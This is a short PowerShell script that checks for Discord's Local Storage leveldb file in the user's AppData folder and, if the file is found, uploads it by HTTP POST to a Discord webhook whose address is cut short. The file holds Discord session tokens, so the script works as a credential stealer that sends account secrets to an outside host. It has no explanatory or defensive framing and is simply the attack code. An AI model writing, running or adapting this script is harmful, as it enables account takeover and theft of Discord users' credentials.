$t="$env:appdata\Discord\Local Storage\leveldb\000005.ldb"
$w="https://discord.com/api/webhooks/..."
if(Test-Path $t){
    $formData = @{
        file = Get-Item $t 
    }
    Invoke-WebRequest -Uri $w -Method Post -Form $formData
}